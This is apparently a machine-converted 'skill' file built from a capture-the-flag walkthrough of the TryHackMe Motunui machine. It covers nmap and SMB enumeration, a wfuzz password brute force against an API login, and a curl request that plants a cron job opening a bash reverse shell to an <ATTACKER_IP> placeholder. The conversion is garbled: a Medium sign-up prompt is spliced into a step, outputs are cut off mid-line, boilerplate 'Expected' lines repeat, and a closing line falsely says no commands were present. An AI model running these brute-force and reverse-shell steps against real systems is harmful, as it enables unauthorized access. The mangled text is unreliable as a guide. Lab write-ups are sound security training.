---
id: challenge-tryhackme-walkthrough-motunui-c54d4f
name: TryHackMe Walkthrough: Motunui
description: > Source: https://medium.com/@abouzennar/tryhackme-walkthrough-motunui-893b8c3412e4
category: web
triggers: [tryhackme walkthrough motunui, tryhackme, web, walkthrough, motunui]
tools: [curl]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups-2026-12-03-bea1d3d629cf
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# TryHackMe Walkthrough: Motunui

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups-2026-12-03-bea1d3d629cf.json` (`TECH-A72D0F561A5275A4`)
**Source validation:** `imported`

## When to use

- TryHackMe Walkthrough: Motunui
- TryHackMe
- web

## Steps

### 1. Recon:

As always, the first step is to run an Nmap scan to see what open ports and services we’re dealing with. I used the following command: ┌──(kali㉿kali)-[~/CTF/motunui] └─$ nmap -sCV 10.10.223.158 Starting Nmap 7.95 ( https://nmap.org ) at 2025-08-14 11:54 EDT Nmap scan report for 10.10.223.158 Host is up (0.14s latency). Not shown: 995 filtered tcp ports (no-response) PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 2048 20:f4:43:ac:39:fe:94:13:7a:ad:3d:e6:5f:b4:7e:71 (RSA) | 256 49:8c:75:e1:78:e9:72:65:de:c9:14:74:0f:d4:1a:81 (ECDSA) |_ 256 0b:b6:27:f9:ad:ed:22:a9:90:ac:9e:b3:85:1b:aa:96 (ED25519) 80/tcp open http Apache

**Expected:** Section objective confirmed; continue to the next documented step.

### 2. **Enumeration:**

Since ports **139** and **445** are open and running **Samba 4.7.6**, I started with SMB enumeration to check for accessible shares or leaked files. enum4linux -a <target$ip> From the results, I identified the following shares: ===================( Share Enumeration on 10.10.223.158 )=============== Sharename Type Comment print$ Disk Printer Drivers traces Disk Network shared files IPC$ IPC IPC Service (motunui server (Samba, Ubuntu)) The **traces** share stood out as potentially interesting. ┌──(kali㉿kali)-[~/CTF/motunui] └─$ smbclient //10.10.223.158/traces Password for [WORKGROUP\kali]: Try "help" to get a list of possible commands. smb: \> ls . D 0 Wed Jul 8 23:48:54 2020 .. D 0 Wed Jul

**Expected:** Section objective confirmed; continue to the next documented step.

### 3. Get AnouartheG’s stories in your inbox

Join Medium for free to get updates from this writer. Remember me for faster sign in I replaced **/v2/** in the URL with **/v1/** and accessed the login route in my browser: ┌──(kali㉿kali)-[~/CTF/motunui] └─$ curl http://api.motunui.thm:3000/v1/login {"message":"please get maui to update these routes"} This endpoint responded with a message revealing a potential username,with this information we can use the username to **bruteforce** the login api with **fuzz** ┌──(kali㉿kali)-[~/CTF/motunui] └─$ wfuzz -w /usr/share/wordlists/rockyou.txt -c -H 'Content-Type: application/json' -d '{"username":"maui","password":"FUZZ"}' --hh 31 -t 50 http://api.motunui.thm:3000/v2/login ************************

**Expected:** Section objective confirmed; continue to the next documented step.

### 4. **Exploit:**

This**hash** serves as an authentication token for other API endpoints, such as **/jobs**. From the API documentation, I knew that: * **GET /jobs** → Lists cron jobs for the authenticated user. * **POST /jobs** → Creates a new cron job. By sending a POST request with my **hash**, I could schedule commands to run on the target system to get a **reverse shell** Victim: curl -H 'Content-Type: application/json' \ -d '{"hash":"<HASH>", "job":"* * * * * /bin/bash -c \'bash -i >& /dev/tcp/<ATTACKER_IP>/<PORT> 0>&1\'"}' \ -X POST http://api.motunui.thm:3000/v2/jobs Atacker: nc -lvnp <port> _And we got a reverse shell._

**Expected:** Section objective confirmed; continue to the next documented step.

### 5. Privilege Escalation:

www-data@motunui:/home/moana$ cat read_me I know you've been on vacation and the last thing you want is me nagging you. But will you please consider not using the same password for all services? It puts us all at risk. I have started planning the new network design in packet tracer, and since you're 'the best engineer this <redacted_password> has seen', go find it and finish it. While exploring the compromised system, I found a file discussing: * **Credential reuse by user _moana_** * **A new network design in Cisco Packet Tracer** Since Cisco Packet Tracer project files typically have the **.pkt** extension, I searched the target for any matching files: www-data@motunui:/home/moana$ find /

**Expected:** Section objective confirmed; continue to the next documented step.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
